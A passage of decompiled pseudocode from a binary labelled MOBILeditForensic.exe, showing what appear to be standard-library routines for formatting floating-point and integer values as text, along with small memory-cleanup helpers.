  ulonglong uVar17;
  ulonglong uVar18;
  char *pcVar19;
  char cVar20;
  int iVar21;
  bool bVar22;
  undefined1 auStackY_728 [32];
  char local_6f7;
  char local_6f6;
  char local_6f5;
  char local_6f4 [4];
  int local_6f0;
  int local_6ec;
  int local_6e8;
  int local_6e4;
  uint local_6e0;
  char *local_6d8;
  char *local_6d0;
  char *local_6c8;
  _Locimp *p_Stack_6c0;
  char *local_6b8;
  _Locimp *p_Stack_6b0;
  char *local_6a8;
  char *local_6a0;
  longlong *local_698;
  char *local_688;
  char *local_680;
  char *local_678;
  int *local_670;
  int *local_668;
  longlong *local_660;
  char **local_658;
  char **local_650;
  undefined8 *local_648;
  int *local_640;
  char **local_638;
  char **local_630;
  char *local_628;
  char **local_620;
  int *local_618;
  undefined8 local_608;
  undefined8 uStack_600;
  longlong local_5f8;
  ulonglong uStack_5f0;
  uint local_5e8;
  undefined4 uStack_5e4;
  undefined4 uStack_5e0;
  undefined4 uStack_5dc;
  longlong local_5d8;
  ulonglong uStack_5d0;
  char local_5c8;
  char acStack_5c7 [1384];
  char local_5f [7];
  ulonglong local_58;
  
  local_58 = DAT_143526600 ^ (ulonglong)auStackY_728;
  iVar15 = 0;
  local_6f7 = *(char *)((longlong)param_4 + 10);
  if (local_6f7 == '\0') {
    local_6f7 = '\x02';
  }
  bVar7 = false;
  bVar3 = false;
  iVar21 = 3;
  cVar20 = 'e';
  local_6e0 = param_4[1];
  bVar22 = false;
  switch((char)param_4[2]) {
  case 'A':
    bVar7 = true;
  case 'a':
    bVar3 = bVar7;
    iVar21 = 4;
    cVar20 = 'p';
    break;
  default:
    bVar22 = true;
    break;
  case 'E':
    bVar7 = true;
  case 'e':
    bVar3 = bVar7;
    if (local_6e0 == 0xffffffff) {
      local_6e0 = 6;
    }
    iVar21 = 1;
    break;
  case 'F':
    bVar7 = true;
  case 'f':
    bVar3 = bVar7;
    if (local_6e0 == 0xffffffff) {
      local_6e0 = 6;
    }
    iVar21 = 2;
    break;
  case 'G':
    bVar7 = true;
  case 'g':
    bVar3 = bVar7;
    if (local_6e0 == 0xffffffff) {
      local_6e0 = 6;
    }
  }
  iVar8 = local_6e0 - 0x432;
  local_6e8 = 0;
  if (0x432 < (int)local_6e0) {
    local_6e0 = 0x432;
    local_6e8 = iVar8;
  }
  piVar16 = param_4;
  local_698 = param_1;
  iVar8 = _dsign(SUB84(param_3,0));
  local_6f5 = iVar8 != 0;
  if (NAN(param_3) || NAN(param_3)) {
    local_6b8 = acStack_5c7;
    if (iVar8 == 0) {
      local_6b8 = &local_5c8;
    }
    local_6b8[0] = 'n';
    local_6b8[1] = 'a';
    local_6b8[2] = 'n';
    local_6b8 = local_6b8 + 3;
  }
  else {
    if (local_6e0 == 0xffffffff) {
      if (bVar22) {
        FUN_1404227c0((longlong *)&local_6b8,&local_5c8,local_5f);
      }
      else {
        FUN_1404221b0((longlong *)&local_6b8,&local_5c8,local_5f,piVar16,iVar21);
      }
    }
    else {
      FUN_1404224a0((longlong *)&local_6b8,&local_5c8,local_5f,piVar16,iVar21,local_6e0);
    }
    p_Stack_6c0 = p_Stack_6b0;
  }
  local_6d8 = &local_5c8;
  local_6f0 = (int)local_6b8 - (int)local_6d8;
  cVar14 = '\0';
  if (local_6f5 == '\0') {
    if (local_6f7 != '\x02') {
      local_6f0 = local_6f0 + 1;
    }
  }
  else {
    local_6d8 = acStack_5c7;
  }
  pcVar13 = local_6d8;
  if (bVar3) {
    for (; pcVar13 != local_6b8; pcVar13 = pcVar13 + 1) {
      cVar2 = *pcVar13;
      if (('`' < cVar2) && (cVar2 < '{')) {
        *pcVar13 = cVar2 + -0x20;
      }
    }
    cVar20 = cVar20 + -0x20;
  }
  bVar22 = ((uint)((ulonglong)param_3 >> 0x34) & 0x7ff) == 0x7ff;
  local_6f6 = '\0';
  local_6ec = 0;
  local_6e4 = 0;
  uStack_600 = 0;
  local_5f8 = 0;
  uStack_5f0 = 0xf;
  local_608 = (char *)0x0;
  iVar8 = 0;
  local_6d0 = local_6b8;
  local_6c8 = local_6b8;
  local_6a8 = local_6b8;
  local_6a0 = local_6b8;
  if (!bVar22) {
    pcVar13 = local_6b8;
    pcVar1 = local_6b8;
    pcVar4 = local_6d8;
    if ((*(char *)((longlong)param_4 + 0xb) != '\0') || ((char)param_4[3] != '\0')) {
      for (; pcVar4 < local_6b8; pcVar4 = pcVar4 + 1) {
        pcVar19 = pcVar4;
        pcVar6 = pcVar4;
        if ((*pcVar4 != '.') && (pcVar19 = pcVar1, pcVar6 = local_6a0, *pcVar4 == cVar20)) {
          pcVar13 = pcVar4;
          local_6d0 = pcVar4;
        }
        local_6a0 = pcVar6;
        pcVar1 = pcVar19;
      }
      local_6a8 = pcVar1;
      if (pcVar13 < pcVar1) {
        local_6a8 = pcVar13;
      }
      if ((*(char *)((longlong)param_4 + 0xb) != '\0') && (pcVar1 == local_6b8)) {
        local_6f0 = local_6f0 + 1;
        cVar14 = '\x01';
        local_6f6 = '\x01';
      }
      if ((char)param_4[3] != '\0') {
        if (param_5 == 0) {
          p_Var9 = std::locale::_Init(true);
          p_Stack_6b0 = p_Var9;
        }
        else {
          p_Var9 = *(_Locimp **)(param_5 + 8);
          p_Stack_6b0 = p_Var9;
          (**(code **)(*(longlong *)p_Var9 + 8))(p_Var9);
        }
        pfVar10 = FUN_1404336d0((longlong)&local_6b8);
        (**(code **)(*(longlong *)pfVar10 + 0x28))(pfVar10,&local_5e8);
        if (0xf < uStack_5f0) {
          pcVar13 = local_608;
          if ((0xfff < uStack_5f0 + 1) &&
             (pcVar13 = *(char **)(local_608 + -8),
             (char *)0x1f < local_608 + (-8 - (longlong)pcVar13))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pcVar13);
        }
        local_608 = (char *)CONCAT44(uStack_5e4,local_5e8);
        uStack_600 = CONCAT44(uStack_5dc,uStack_5e0);
        local_5f8 = local_5d8;
        uStack_5f0 = uStack_5d0;
        local_5d8 = 0;
        uStack_5d0 = 0xf;
        local_5e8 = local_5e8 & 0xffffff00;
        if ((p_Var9 != (_Locimp *)0x0) &&
           (puVar11 = (undefined8 *)(**(code **)(*(longlong *)p_Var9 + 0x10))(p_Var9),
           puVar11 != (undefined8 *)0x0)) {
          (**(code **)*puVar11)(puVar11,1);
        }
        pcVar13 = (char *)&local_608;
        if (0xf < uStack_5f0) {
          pcVar13 = local_608;
        }
        uVar17 = (longlong)local_6a8 - (longlong)local_6d8;
        if ((local_5f8 != 0) && (uVar18 = (ulonglong)*pcVar13, uVar18 < uVar17)) {
          pcVar1 = pcVar13 + local_5f8;
          do {
            uVar17 = uVar17 - (longlong)(char)uVar18;
            iVar15 = iVar15 + 1;
            if (pcVar13 + 1 != pcVar1) {
              pcVar13 = pcVar13 + 1;
            }
            uVar18 = (ulonglong)*pcVar13;
          } while (uVar18 < uVar17);
        }
        local_6f0 = local_6f0 + iVar15;
        pcVar13 = local_6d0;
        cVar14 = local_6f6;
        local_6e4 = iVar15;
      }
    }
    if (iVar21 == 1) {
LAB_14042578e:
      if (((local_6e8 != 0) && (*(char *)((longlong)param_4 + 0xb) == '\0')) &&
         ((char)param_4[3] == '\0')) {
        do {
          pcVar13 = pcVar13 + -1;
          local_6d0 = pcVar13;
        } while (*pcVar13 != cVar20);
      }
    }
    else if (iVar21 != 2) {
      if (iVar21 == 3) {
        iVar8 = local_6ec;
        if ((*(char *)((longlong)param_4 + 0xb) != '\0') &&
           (((char)param_4[2] == 'g' || ((char)param_4[2] == 'G')))) {
          iVar15 = (int)pcVar13 - (int)local_6d8;
          if (cVar14 == '\0') {
            iVar15 = iVar15 + -1;
          }
          iVar8 = (local_6e8 - iVar15) + local_6e0;
          local_6ec = iVar8;
          if (((pcVar13 == local_6c8) && (ABS(param_3) <= 1.0 && ABS(param_3) != 1.0)) &&
             (pcVar13 = local_6d8, param_3 != 0.0)) {
            for (; pcVar13 < local_6c8; pcVar13 = pcVar13 + 1) {
              if (*pcVar13 == '0') {
                iVar8 = iVar8 + 1;
                local_6ec = iVar8;
              }
              else if (*pcVar13 != '.') break;
            }
          }
        }
        goto LAB_1404257cc;
      }
      goto LAB_14042578e;
    }
    local_6ec = local_6e8;
    iVar8 = local_6e8;
  }
LAB_1404257cc:
  plVar5 = local_698;
  local_6f0 = local_6f0 + iVar8;
  if (((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0'))
     || (bVar22)) {
    local_6f4[0] = '\0';
  }
  else {
    local_6f4[0] = '\x01';
  }
  local_688 = &local_6f7;
  local_680 = &local_6f5;
  local_678 = local_6f4;
  local_670 = &local_6f0;
  local_660 = &param_5;
  local_658 = &local_6d8;
  local_650 = &local_6a8;
  local_648 = &local_608;
  local_640 = &local_6e4;
  local_638 = &local_6a0;
  local_630 = &local_6c8;
  local_628 = &local_6f6;
  local_620 = &local_6d0;
  local_618 = &local_6ec;
  local_668 = param_4;
  if (local_6f4[0] == '\0') {
    FUN_14042bd30(local_698,param_2,local_6f0,param_4,'\x02',&local_688);
    if (uStack_5f0 < 0x10) {
      return plVar5;
    }
    pcVar13 = local_608;
    if (uStack_5f0 + 1 < 0x1000) goto LAB_1404258c3;
    pcVar13 = *(char **)(local_608 + -8);
    lVar12 = (longlong)local_608 - (longlong)pcVar13;
  }
  else {
    FUN_140438640(&local_688,local_698,param_2);
    if (uStack_5f0 < 0x10) {
      return plVar5;
    }
    pcVar13 = local_608;
    if (uStack_5f0 + 1 < 0x1000) goto LAB_1404258c3;
    pcVar13 = *(char **)(local_608 + -8);
    lVar12 = (longlong)local_608 - (longlong)pcVar13;
  }
  if (0x1f < lVar12 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_1404258c3:
  thunk_FUN_140e3676c(pcVar13);
  return plVar5;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404259b0 | MOBILeditForensic.exe.c:682299] */
undefined8 * FUN_1404259b0(undefined8 *param_1,undefined8 *param_2,double param_3)

{
  char cVar1;
  int iVar2;
  char *pcVar3;
  char *pcVar4;
  undefined1 auStack_88 [32];
  undefined4 local_68;
  undefined4 local_60;
  char *local_58 [2];
  char local_48 [24];
  ulonglong local_30 [3];
  
  local_30[0] = DAT_143526600 ^ (ulonglong)auStack_88;
  if (NAN(param_3)) {
    iVar2 = _ldsign(SUB84(param_3,0));
    pcVar4 = local_48;
    if (iVar2 != 0) {
      local_48[0] = '-';
      pcVar4 = local_48 + 1;
    }
    pcVar4[0] = 'n';
    pcVar4[1] = 'a';
    pcVar4[2] = 'n';
    pcVar3 = pcVar4 + 3;
    if (pcVar4 + 3 != local_48) goto LAB_140425a4e;
  }
  local_60 = 0;
  local_68 = 0;
  FUN_1404227c0((longlong *)local_58,local_48,(char *)local_30);
  pcVar3 = local_58[0];
LAB_140425a4e:
  for (pcVar4 = local_48; pcVar4 != pcVar3; pcVar4 = pcVar4 + 1) {
    cVar1 = *pcVar4;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    *(char *)(param_2[2] + param_2[1]) = cVar1;
    param_2[2] = param_2[2] + 1;
  }
  *param_1 = param_2;
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140425ad0 | MOBILeditForensic.exe.c:682348] */
longlong *
FUN_140425ad0(longlong *param_1,undefined8 *param_2,double param_3,int *param_4,longlong param_5)

{
  char *pcVar1;
  char cVar2;
  bool bVar3;
  char *pcVar4;
  longlong *plVar5;
  char *pcVar6;
  bool bVar7;
  int iVar8;
  _Locimp *p_Var9;
  facet *pfVar10;
  undefined8 *puVar11;
  longlong lVar12;
  char *pcVar13;
  char cVar14;
  int iVar15;
  int *piVar16;
  ulonglong uVar17;
  ulonglong uVar18;
  char *pcVar19;
  char cVar20;
  int iVar21;
  bool bVar22;
  undefined1 auStackY_728 [32];
  char local_6f7;
  char local_6f6;
  char local_6f5;
  char local_6f4 [4];
  int local_6f0;
  int local_6ec;
  int local_6e8;
  int local_6e4;
  uint local_6e0;
  char *local_6d8;
  char *local_6d0;
  char *local_6c8;
  _Locimp *p_Stack_6c0;
  char *local_6b8;
  _Locimp *p_Stack_6b0;
  char *local_6a8;
  char *local_6a0;
  longlong *local_698;
  char *local_688;
  char *local_680;
  char *local_678;
  int *local_670;
  int *local_668;
  longlong *local_660;
  char **local_658;
  char **local_650;
  undefined8 *local_648;
  int *local_640;
  char **local_638;
  char **local_630;
  char *local_628;
  char **local_620;
  int *local_618;
  undefined8 local_608;
  undefined8 uStack_600;
  longlong local_5f8;
  ulonglong uStack_5f0;
  uint local_5e8;
  undefined4 uStack_5e4;
  undefined4 uStack_5e0;
  undefined4 uStack_5dc;
  longlong local_5d8;
  ulonglong uStack_5d0;
  char local_5c8;
  char acStack_5c7 [1384];
  char local_5f [7];
  ulonglong local_58;
  
  local_58 = DAT_143526600 ^ (ulonglong)auStackY_728;
  iVar15 = 0;
  local_6f7 = *(char *)((longlong)param_4 + 10);
  if (local_6f7 == '\0') {
    local_6f7 = '\x02';
  }
  bVar7 = false;
  bVar3 = false;
  iVar21 = 3;
  cVar20 = 'e';
  local_6e0 = param_4[1];
  bVar22 = false;
  switch((char)param_4[2]) {
  case 'A':
    bVar7 = true;
  case 'a':
    bVar3 = bVar7;
    iVar21 = 4;
    cVar20 = 'p';
    break;
  default:
    bVar22 = true;
    break;
  case 'E':
    bVar7 = true;
  case 'e':
    bVar3 = bVar7;
    if (local_6e0 == 0xffffffff) {
      local_6e0 = 6;
    }
    iVar21 = 1;
    break;
  case 'F':
    bVar7 = true;
  case 'f':
    bVar3 = bVar7;
    if (local_6e0 == 0xffffffff) {
      local_6e0 = 6;
    }
    iVar21 = 2;
    break;
  case 'G':
    bVar7 = true;
  case 'g':
    bVar3 = bVar7;
    if (local_6e0 == 0xffffffff) {
      local_6e0 = 6;
    }
  }
  iVar8 = local_6e0 - 0x432;
  local_6e8 = 0;
  if (0x432 < (int)local_6e0) {
    local_6e0 = 0x432;
    local_6e8 = iVar8;
  }
  piVar16 = param_4;
  local_698 = param_1;
  iVar8 = _ldsign(SUB84(param_3,0));
  local_6f5 = iVar8 != 0;
  if (NAN(param_3) || NAN(param_3)) {
    local_6b8 = acStack_5c7;
    if (iVar8 == 0) {
      local_6b8 = &local_5c8;
    }
    local_6b8[0] = 'n';
    local_6b8[1] = 'a';
    local_6b8[2] = 'n';
    local_6b8 = local_6b8 + 3;
  }
  else {
    if (local_6e0 == 0xffffffff) {
      if (bVar22) {
        FUN_1404227c0((longlong *)&local_6b8,&local_5c8,local_5f);
      }
      else {
        FUN_1404221b0((longlong *)&local_6b8,&local_5c8,local_5f,piVar16,iVar21);
      }
    }
    else {
      FUN_1404224a0((longlong *)&local_6b8,&local_5c8,local_5f,piVar16,iVar21,local_6e0);
    }
    p_Stack_6c0 = p_Stack_6b0;
  }
  local_6d8 = &local_5c8;
  local_6f0 = (int)local_6b8 - (int)local_6d8;
  cVar14 = '\0';
  if (local_6f5 == '\0') {
    if (local_6f7 != '\x02') {
      local_6f0 = local_6f0 + 1;
    }
  }
  else {
    local_6d8 = acStack_5c7;
  }
  pcVar13 = local_6d8;
  if (bVar3) {
    for (; pcVar13 != local_6b8; pcVar13 = pcVar13 + 1) {
      cVar2 = *pcVar13;
      if (('`' < cVar2) && (cVar2 < '{')) {
        *pcVar13 = cVar2 + -0x20;
      }
    }
    cVar20 = cVar20 + -0x20;
  }
  bVar22 = ((uint)((ulonglong)param_3 >> 0x34) & 0x7ff) == 0x7ff;
  local_6f6 = '\0';
  local_6ec = 0;
  local_6e4 = 0;
  uStack_600 = 0;
  local_5f8 = 0;
  uStack_5f0 = 0xf;
  local_608 = (char *)0x0;
  iVar8 = 0;
  local_6d0 = local_6b8;
  local_6c8 = local_6b8;
  local_6a8 = local_6b8;
  local_6a0 = local_6b8;
  if (!bVar22) {
    pcVar13 = local_6b8;
    pcVar1 = local_6b8;
    pcVar4 = local_6d8;
    if ((*(char *)((longlong)param_4 + 0xb) != '\0') || ((char)param_4[3] != '\0')) {
      for (; pcVar4 < local_6b8; pcVar4 = pcVar4 + 1) {
        pcVar19 = pcVar4;
        pcVar6 = pcVar4;
        if ((*pcVar4 != '.') && (pcVar19 = pcVar1, pcVar6 = local_6a0, *pcVar4 == cVar20)) {
          pcVar13 = pcVar4;
          local_6d0 = pcVar4;
        }
        local_6a0 = pcVar6;
        pcVar1 = pcVar19;
      }
      local_6a8 = pcVar1;
      if (pcVar13 < pcVar1) {
        local_6a8 = pcVar13;
      }
      if ((*(char *)((longlong)param_4 + 0xb) != '\0') && (pcVar1 == local_6b8)) {
        local_6f0 = local_6f0 + 1;
        cVar14 = '\x01';
        local_6f6 = '\x01';
      }
      if ((char)param_4[3] != '\0') {
        if (param_5 == 0) {
          p_Var9 = std::locale::_Init(true);
          p_Stack_6b0 = p_Var9;
        }
        else {
          p_Var9 = *(_Locimp **)(param_5 + 8);
          p_Stack_6b0 = p_Var9;
          (**(code **)(*(longlong *)p_Var9 + 8))(p_Var9);
        }
        pfVar10 = FUN_1404336d0((longlong)&local_6b8);
        (**(code **)(*(longlong *)pfVar10 + 0x28))(pfVar10,&local_5e8);
        if (0xf < uStack_5f0) {
          pcVar13 = local_608;
          if ((0xfff < uStack_5f0 + 1) &&
             (pcVar13 = *(char **)(local_608 + -8),
             (char *)0x1f < local_608 + (-8 - (longlong)pcVar13))) {
                    // WARNING: Subroutine does not return
            _invalid_parameter_noinfo_noreturn();
          }
          thunk_FUN_140e3676c(pcVar13);
        }
        local_608 = (char *)CONCAT44(uStack_5e4,local_5e8);
        uStack_600 = CONCAT44(uStack_5dc,uStack_5e0);
        local_5f8 = local_5d8;
        uStack_5f0 = uStack_5d0;
        local_5d8 = 0;
        uStack_5d0 = 0xf;
        local_5e8 = local_5e8 & 0xffffff00;
        if ((p_Var9 != (_Locimp *)0x0) &&
           (puVar11 = (undefined8 *)(**(code **)(*(longlong *)p_Var9 + 0x10))(p_Var9),
           puVar11 != (undefined8 *)0x0)) {
          (**(code **)*puVar11)(puVar11,1);
        }
        pcVar13 = (char *)&local_608;
        if (0xf < uStack_5f0) {
          pcVar13 = local_608;
        }
        uVar17 = (longlong)local_6a8 - (longlong)local_6d8;
        if ((local_5f8 != 0) && (uVar18 = (ulonglong)*pcVar13, uVar18 < uVar17)) {
          pcVar1 = pcVar13 + local_5f8;
          do {
            uVar17 = uVar17 - (longlong)(char)uVar18;
            iVar15 = iVar15 + 1;
            if (pcVar13 + 1 != pcVar1) {
              pcVar13 = pcVar13 + 1;
            }
            uVar18 = (ulonglong)*pcVar13;
          } while (uVar18 < uVar17);
        }
        local_6f0 = local_6f0 + iVar15;
        pcVar13 = local_6d0;
        cVar14 = local_6f6;
        local_6e4 = iVar15;
      }
    }
    if (iVar21 == 1) {
LAB_140425fae:
      if (((local_6e8 != 0) && (*(char *)((longlong)param_4 + 0xb) == '\0')) &&
         ((char)param_4[3] == '\0')) {
        do {
          pcVar13 = pcVar13 + -1;
          local_6d0 = pcVar13;
        } while (*pcVar13 != cVar20);
      }
    }
    else if (iVar21 != 2) {
      if (iVar21 == 3) {
        iVar8 = local_6ec;
        if ((*(char *)((longlong)param_4 + 0xb) != '\0') &&
           (((char)param_4[2] == 'g' || ((char)param_4[2] == 'G')))) {
          iVar15 = (int)pcVar13 - (int)local_6d8;
          if (cVar14 == '\0') {
            iVar15 = iVar15 + -1;
          }
          iVar8 = (local_6e8 - iVar15) + local_6e0;
          local_6ec = iVar8;
          if (((pcVar13 == local_6c8) && (ABS(param_3) <= 1.0 && ABS(param_3) != 1.0)) &&
             (pcVar13 = local_6d8, param_3 != 0.0)) {
            for (; pcVar13 < local_6c8; pcVar13 = pcVar13 + 1) {
              if (*pcVar13 == '0') {
                iVar8 = iVar8 + 1;
                local_6ec = iVar8;
              }
              else if (*pcVar13 != '.') break;
            }
          }
        }
        goto LAB_140425fec;
      }
      goto LAB_140425fae;
    }
    local_6ec = local_6e8;
    iVar8 = local_6e8;
  }
LAB_140425fec:
  plVar5 = local_698;
  local_6f0 = local_6f0 + iVar8;
  if (((*(char *)((longlong)param_4 + 0xd) == '\0') || (*(char *)((longlong)param_4 + 9) != '\0'))
     || (bVar22)) {
    local_6f4[0] = '\0';
  }
  else {
    local_6f4[0] = '\x01';
  }
  local_688 = &local_6f7;
  local_680 = &local_6f5;
  local_678 = local_6f4;
  local_670 = &local_6f0;
  local_660 = &param_5;
  local_658 = &local_6d8;
  local_650 = &local_6a8;
  local_648 = &local_608;
  local_640 = &local_6e4;
  local_638 = &local_6a0;
  local_630 = &local_6c8;
  local_628 = &local_6f6;
  local_620 = &local_6d0;
  local_618 = &local_6ec;
  local_668 = param_4;
  if (local_6f4[0] == '\0') {
    FUN_14042bea0(local_698,param_2,local_6f0,param_4,'\x02',&local_688);
    if (uStack_5f0 < 0x10) {
      return plVar5;
    }
    pcVar13 = local_608;
    if (uStack_5f0 + 1 < 0x1000) goto LAB_1404260e3;
    pcVar13 = *(char **)(local_608 + -8);
    lVar12 = (longlong)local_608 - (longlong)pcVar13;
  }
  else {
    FUN_1404389c0(&local_688,local_698,param_2);
    if (uStack_5f0 < 0x10) {
      return plVar5;
    }
    pcVar13 = local_608;
    if (uStack_5f0 + 1 < 0x1000) goto LAB_1404260e3;
    pcVar13 = *(char **)(local_608 + -8);
    lVar12 = (longlong)local_608 - (longlong)pcVar13;
  }
  if (0x1f < lVar12 - 8U) {
                    // WARNING: Subroutine does not return
    _invalid_parameter_noinfo_noreturn();
  }
LAB_1404260e3:
  thunk_FUN_140e3676c(pcVar13);
  return plVar5;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x1404261d0 | MOBILeditForensic.exe.c:682717] */
undefined8 * FUN_1404261d0(undefined8 *param_1,undefined8 *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  size_t _Size;
  undefined1 *puVar4;
  ulonglong uVar5;
  ulonglong *_Src;
  undefined1 auStack_a8 [32];
  undefined1 local_88 [24];
  undefined1 local_70 [71];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStack_a8;
  puVar3 = local_88;
  if ((longlong)param_3 < 0) {
    local_88[0] = 0x2d;
    puVar3 = local_88 + 1;
  }
  _Src = local_28;
  uVar5 = -param_3;
  if (-1 < (longlong)param_3) {
    uVar5 = param_3;
  }
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar2 = uVar5 / 10;
    *(char *)_Src = (char)uVar5 + (char)uVar2 * -10 + '0';
    uVar5 = uVar2;
  } while (uVar2 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)(local_70 + -(longlong)puVar3) < (longlong)_Size) {
    puVar3 = local_70;
    puVar4 = local_88;
  }
  else {
    memcpy(puVar3,_Src,_Size);
    puVar3 = puVar3 + _Size;
    puVar4 = local_88;
    if (local_88 == puVar3) goto LAB_1404262f1;
  }
  do {
    uVar1 = *puVar4;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      (**(code **)*param_2)(param_2);
    }
    puVar4 = puVar4 + 1;
    *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
    param_2[2] = param_2[2] + 1;
  } while (puVar4 != puVar3);
LAB_1404262f1:
  *param_1 = param_2;
  return param_1;
}


/* [VA: 0x140426330 | MOBILeditForensic.exe.c:682777] */
longlong *
FUN_140426330(longlong *param_1,undefined8 *param_2,ulonglong param_3,undefined8 *param_4,
             longlong param_5)

{
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  local_18 = *(undefined4 *)(param_4 + 2);
  local_28 = *param_4;
  uStack_20 = param_4[1];
  FUN_14042d700(param_1,param_2,param_3,(int *)&local_28,param_5);
  return param_1;
}



// WARNING: Function: __security_check_cookie replaced with injection: security_check_cookie


/* [VA: 0x140426370 | MOBILeditForensic.exe.c:682797] */
undefined8 * FUN_140426370(undefined8 *param_1,undefined8 *param_2,ulonglong param_3)

{
  undefined1 uVar1;
  ulonglong uVar2;
  undefined1 *puVar3;
  size_t _Size;
  undefined1 *puVar4;
  ulonglong *_Src;
  undefined8 uStack_b0;
  undefined1 auStack_a8 [32];
  undefined1 local_88 [24];
  undefined1 local_70 [71];
  undefined1 local_29;
  ulonglong local_28 [2];
  
  local_28[0] = DAT_143526600 ^ (ulonglong)auStack_a8;
  _Src = local_28;
  do {
    _Src = (ulonglong *)((longlong)_Src + -1);
    uVar2 = param_3 / 10;
    *(char *)_Src = (char)param_3 + (char)uVar2 * -10 + '0';
    param_3 = uVar2;
  } while (uVar2 != 0);
  _Size = (longlong)local_28 - (longlong)_Src;
  if ((longlong)_Size < 0x19) {
    uStack_b0 = 0x14042640f;
    memcpy(local_88,_Src,_Size);
    puVar3 = local_88 + _Size;
    if (local_88 == puVar3) goto LAB_140426469;
  }
  else {
    puVar3 = local_70;
  }
  puVar4 = local_88;
  do {
    uVar1 = *puVar4;
    if ((ulonglong)param_2[3] < param_2[2] + 1) {
      uStack_b0 = 0x140426449;
      (**(code **)*param_2)(param_2);
    }
    puVar4 = puVar4 + 1;
    *(undefined1 *)(param_2[2] + param_2[1]) = uVar1;
    param_2[2] = param_2[2] + 1;
  } while (puVar4 != puVar3);
LAB_140426469:
  *param_1 = param_2;
  return param_1;
}


/* [VA: 0x1404264a0 | MOBILeditForensic.exe.c:682849] */
longlong *
FUN_1404264a0(longlong *param_1,undefined8 *param_2,ulonglong param_3,undefined8 *param_4,
             longlong param_5)

{
  undefined8 local_28;
  undefined8 uStack_20;
  undefined4 local_18;
  
  local_18 = *(undefined4 *)(param_4 + 2);
  local_28 = *param_4;
  uStack_20 = param_4[1];
  FUN_14042dbc0(param_1,param_2,param_3,(int *)&local_28,param_5);
  return param_1;
}


/* [VA: 0x140426510 | MOBILeditForensic.exe.c:682867] */
void FUN_140426510(undefined8 param_1,void *param_2)

{
  FUN_14043e3e0((longlong *)((longlong)param_2 + 0x50));
  FUN_1404371b0((longlong)param_2 + 0x20);
  thunk_FUN_140e3676c(param_2);
  return;
}


/* [VA: 0x140426550 | MOBILeditForensic.exe.c:682878] */
void FUN_140426550(undefined8 param_1,void *param_2)

{
  void *pvVar1;
  void *pvVar2;
  
  FUN_1404369e0((longlong *)((longlong)param_2 + 0x40));
  if (0xf < *(ulonglong *)((longlong)param_2 + 0x38)) {
    pvVar1 = *(void **)((longlong)param_2 + 0x20);
    pvVar2 = pvVar1;
    if ((0xfff < *(ulonglong *)((longlong)param_2 + 0x38) + 1) &&
       (pvVar2 = *(void **)((longlong)pvVar1 + -8),
       0x1f < (ulonglong)((longlong)pvVar1 + (-8 - (longlong)pvVar2)))) {
                    // WARNING: Subroutine does not return
      _invalid_parameter_noinfo_noreturn();
    }
    thunk_FUN_140e3676c(pvVar2);
  }
  *(undefined8 *)((longlong)param_2 + 0x30) = 0;
  *(undefined8 *)((longlong)param_2 + 0x38) = 0xf;
  *(undefined1 *)((longlong)param_2 + 0x20) = 0;
  thunk_FUN_140e3676c(param_2);
  return;
}


/* [VA: 0x1404265d0 | MOBILeditForensic.exe.c:682905] */
void FUN_1404265d0(undefined8 param_1,void *param_2)

{
  FUN_1403ea910((longlong)param_2 + 0x28);
  thunk_FUN_140e3676c(param_2);
  return;
}


/* [VA: 0x140426600 | MOBILeditForensic.exe.c:682915] */
char * FUN_140426600(char *param_1,longlong param_2,ulonglong param_3)

{
  undefined8 *puVar1;
  undefined4 uVar2;
  ulonglong uVar3;
  ulonglong uVar4;
  undefined8 uVar5;
  undefined8 uVar6;
  longlong lVar7;
  
  uVar3 = *(ulonglong *)(param_2 + 8);
  if (param_3 < uVar3) {
    uVar4 = *(ulonglong *)(*(longlong *)(param_2 + 0x10) + param_3 * 8);
    lVar7 = (uVar4 & 0xfffffffffffffff) + *(longlong *)(param_2 + 0x10);
    switch((uint)(uVar4 >> 0x3c)) {
    case 1:
      uVar2 = *(undefined4 *)(lVar7 + uVar3 * 8);
      *param_1 = '\x01';
      *(undefined4 *)(param_1 + 8) = uVar2;
      return param_1;
    case 2:
      *(undefined4 *)(param_1 + 8) = *(undefined4 *)(lVar7 + uVar3 * 8);
      *param_1 = '\x02';
      return param_1;
    case 3:
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(lVar7 + uVar3 * 8);
      *param_1 = '\x03';
      return param_1;
    case 4:
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(lVar7 + uVar3 * 8);
      *param_1 = '\x04';
      return param_1;
    case 5:
      param_1[8] = *(char *)(lVar7 + uVar3 * 8);
      *param_1 = '\x05';
      return param_1;
    case 6:
      param_1[8] = *(char *)(lVar7 + uVar3 * 8);
      *param_1 = '\x06';
      return param_1;
    case 7:
      *(undefined4 *)(param_1 + 8) = *(undefined4 *)(lVar7 + uVar3 * 8);
      *param_1 = '\a';
      return param_1;
    case 8:
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(lVar7 + uVar3 * 8);
      *param_1 = '\b';
      return param_1;
    case 9:
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(lVar7 + uVar3 * 8);
      *param_1 = '\t';
      return param_1;
    case 10:
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(lVar7 + uVar3 * 8);
      *param_1 = '\n';
      return param_1;
    case 0xb:
      *(undefined8 *)(param_1 + 8) = *(undefined8 *)(lVar7 + uVar3 * 8);
      *param_1 = '\v';
      return param_1;
    case 0xc:
      puVar1 = (undefined8 *)(lVar7 + uVar3 * 8);
